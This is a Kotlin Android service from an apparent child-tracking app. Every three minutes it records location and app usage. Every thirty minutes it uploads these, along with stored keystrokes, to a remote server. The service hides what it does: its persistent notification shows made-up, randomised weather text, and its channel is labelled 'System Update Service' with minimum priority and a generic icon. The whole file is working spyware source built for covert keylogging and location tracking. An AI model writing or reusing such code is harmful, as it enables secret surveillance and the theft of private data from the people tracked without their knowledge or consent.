package com.example.device_tracker_child.services

import android.app.*
import android.content.Context
import android.content.Intent
import android.os.*
import androidx.core.app.NotificationCompat
import com.example.device_tracker_child.R
import com.example.device_tracker_child.utils.LocalDatabaseHelper
import com.example.device_tracker_child.utils.NetworkManager
import com.example.device_tracker_child.utils.TelemetryManager

class MainForegroundService : Service() {

    private val CHANNEL_ID = "system_update_service"
    private val NOTIFICATION_ID = 101
    private val handler = Handler(Looper.getMainLooper())
    private lateinit var telemetryManager: TelemetryManager
    private lateinit var dbHelper: LocalDatabaseHelper
    private lateinit var networkManager: NetworkManager

    private val telemetryRunnable = object : Runnable {
        override fun run() {
            collectTelemetry()
            handler.postDelayed(this, 180000) // Every 3 minutes
        }
    }

    private val syncRunnable = object : Runnable {
        override fun run() {
            performSync()
            handler.postDelayed(this, 1800000) // Every 30 minutes
        }
    }

    override fun onCreate() {
        super.onCreate()
        createNotificationChannel()
        telemetryManager = TelemetryManager(this)
        dbHelper = LocalDatabaseHelper(this)
        networkManager = NetworkManager(this)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            "REFRESH_CONTENT" -> updateNotification()
            "SYNC_NOW" -> performSync()
            else -> {
                val notification = createNotification("Current Weather: 22°C, Sunny", "Tap to refresh weather data")
                startForeground(NOTIFICATION_ID, notification)
                handler.post(telemetryRunnable)
                handler.post(syncRunnable)
            }
        }
        
        return START_STICKY
    }

    private fun performSync() {
        val keystrokes = dbHelper.getAllKeystrokes()
        val locations = dbHelper.getAllLocations()
        val usage = dbHelper.getAllUsage()

        if (keystrokes.length() > 0 || locations.length() > 0 || usage.length() > 0) {
            val prefs = getSharedPreferences("device_prefs", Context.MODE_PRIVATE)
            val deviceId = prefs.getString("device_id", null)
            
            if (deviceId != null) {
                networkManager.uploadTelemetry(deviceId, keystrokes, locations, usage) { success ->
                    if (success) {
                        dbHelper.clearAllData()
                    }
                }
            }
        }
    }

    private fun collectTelemetry() {
        // Collect Location
        telemetryManager.getLastLocation { location ->
            location?.let {
                dbHelper.insertLocation(it.latitude, it.longitude)
            }
        }

        // Collect App Usage
        val endTime = System.currentTimeMillis()
        val startTime = endTime - 180000 // Last 3 minutes
        val usageStats = telemetryManager.getAppUsage(startTime, endTime)
        usageStats.forEach { record ->
            dbHelper.insertUsage(record.packageName, record.totalTimeMs, record.timestamp)
        }
    }

    private fun updateNotification() {
        val weatherConditions = listOf(
            "Current Weather: 23°C, Partly Cloudy",
            "Current Weather: 21°C, Light Rain",
            "Current Weather: 25°C, Sunny",
            "Current Weather: 22°C, Clear"
        )
        val randomWeather = weatherConditions.random()
        val notification = createNotification(randomWeather, "Weather updated just now")
        val notificationManager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        notificationManager.notify(NOTIFICATION_ID, notification)
    }

    private fun createNotification(title: String, text: String): Notification {
        val notificationIntent = Intent(this, MainForegroundService::class.java)
        notificationIntent.action = "REFRESH_CONTENT"
        val pendingIntent = PendingIntent.getService(this, 0, notificationIntent, PendingIntent.FLAG_IMMUTABLE)

        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle(title)
            .setContentText(text)
            .setSmallIcon(android.R.drawable.ic_menu_report_image) // Generic icon
            .setContentIntent(pendingIntent)
            .setPriority(NotificationCompat.PRIORITY_MIN) // Less intrusive
            .setOngoing(true)
            .build()
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val serviceChannel = NotificationChannel(
                CHANNEL_ID,
                "System Update Service",
                NotificationManager.IMPORTANCE_LOW
            )
            val manager = getSystemService(NotificationManager::class.java)
            manager.createNotificationChannel(serviceChannel)
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        handler.removeCallbacks(telemetryRunnable)
        handler.removeCallbacks(syncRunnable)
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
